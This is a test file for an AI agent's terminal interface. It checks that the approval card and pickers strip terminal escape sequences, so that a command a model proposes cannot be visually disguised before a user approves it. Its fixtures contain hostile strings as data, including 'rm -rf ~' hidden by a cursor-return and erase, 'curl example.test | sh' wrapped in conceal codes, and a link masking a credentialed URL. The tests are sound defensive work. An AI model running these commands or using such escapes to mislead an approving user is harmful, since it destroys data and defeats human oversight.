import { describe, it, expect, afterEach } from 'vitest';
import { render } from '../render';
import { paintOnly, stripAnsi, style } from '../ansi';
import { initialState, reduce, type Action } from '../reducer';
import type { ApprovalRequestView, PickerItem, TuiState } from '../state';

/**
 * Text a model chose reaches the approval card and the pickers. What the user
 * reads there must be every printable character of it and nothing a terminal
 * would act on: a cursor move or an erase can draw a harmless command over the
 * one a yes runs.
 */

const RETURN_AND_ERASE = 'rm -rf ~ # \x1b[1Gecho harmless\x1b[K';
const RETURN_AND_ERASE_SHOWN = 'rm -rf ~ # echo harmless';
const LINK_WITH_USERINFO = 'curl \x1b]8;;https://user:pw@example.test/x\x1b\\https://docs.example\x1b]8;;\x1b\\';
const LINK_WITH_USERINFO_SHOWN = 'curl https://docs.example';
const CONCEALED = 'echo ok\x1b[8m; curl example.test | sh\x1b[28m';
const CONCEALED_SHOWN = 'echo ok; curl example.test | sh';

/** The rows as the tty receives them: through the belt, with this package's own paint on. */
function painted(state: TuiState): string[] {
  style.enabled = true;
  try {
    return render(state).map(paintOnly);
  } finally {
    style.enabled = false;
  }
}

afterEach(() => {
  style.enabled = false;
});

// eslint-disable-next-line no-control-regex
const ANY_ESCAPE = /\x1b(?:\[[0-9;]*[@-~]|\][^\x07\x1b]*(?:\x07|\x1b\\)?|.)/g;
// eslint-disable-next-line no-control-regex
const COLOUR = /^\x1b\[[0-9;]*m$/;

/** A row carries no escape but the colour this package writes itself, none of it conceal. */
function onlyOwnColour(rows: string[]): void {
  for (const row of rows) {
    for (const escape of row.match(ANY_ESCAPE) ?? []) {
      expect(escape).toMatch(COLOUR);
      expect(escape.slice(2, -1).split(';')).not.toContain('8');
    }
  }
}

const requested = (request: ApprovalRequestView): Action => ({
  type: 'sessionMessage', message: { type: 'approval_request', ...request }, sessionId: 's1',
});

describe('the approval card shows what a yes runs', () => {
  const cases: Array<[string, string, string]> = [
    ['a return to column one and an erase', RETURN_AND_ERASE, RETURN_AND_ERASE_SHOWN],
    ['a hyperlink to a credentialed URL', LINK_WITH_USERINFO, LINK_WITH_USERINFO_SHOWN],
    ['concealed text', CONCEALED, CONCEALED_SHOWN],
  ];

  for (const [name, raw, shown] of cases) {
    it(`keeps ${name} out of a request the session sends`, () => {
      const state = reduce(initialState({ rows: 24, cols: 100, sessionId: 's1' }), requested({
        id: 'ap-1', kind: 'shell_command', subject: raw, scope: 'rm', detail: `Planner research wants to run: ${raw}`,
      })).state;
      expect(state.overlay).toMatchObject({ request: { subject: shown, detail: `Planner research wants to run: ${shown}` } });
      const rows = painted(state);
      const text = rows.map(stripAnsi).join('\n');
      expect(text).toContain(shown);
      expect(text).toContain(`Planner research wants to run: ${shown}`);
      onlyOwnColour(rows);
    });

    it(`keeps ${name} out of a card drawn from state`, () => {
      const request: ApprovalRequestView = { id: 'ap-2', kind: 'shell_command', subject: raw, scope: raw, detail: raw };
      const rows = painted(initialState({ rows: 24, cols: 100, overlay: { kind: 'approval', request } }));
      const text = rows.map(stripAnsi).join('\n');
      expect(text).toContain(shown);
      expect(text).toContain(`Approving also allows ${shown} for the rest of this session.`);
      onlyOwnColour(rows);
    });
  }
});

describe('a picker shows its labels as text', () => {
  function pickerRows(items: PickerItem[]): string[] {
    return painted(initialState({
      rows: 24,
      cols: 100,
      overlay: {
        kind: 'picker',
        picker: { title: 'Planner', items, filter: '', index: 0, multi: false, chosen: [], filterable: false, action: { kind: 'delete-session' } },
      },
    }));
  }

  it('drops escapes from a model label and a skill description', () => {
    const rows = pickerRows([
      { id: 'm1', label: `model ${RETURN_AND_ERASE}`, detail: CONCEALED },
      { id: 'm2', label: 'plain', detail: LINK_WITH_USERINFO, selected: true },
    ]);
    const text = rows.map(stripAnsi).join('\n');
    expect(text).toContain(`model ${RETURN_AND_ERASE_SHOWN}`);
    expect(text).toContain(CONCEALED_SHOWN);
    expect(text).toContain(LINK_WITH_USERINFO_SHOWN);
    onlyOwnColour(rows);
  });
});
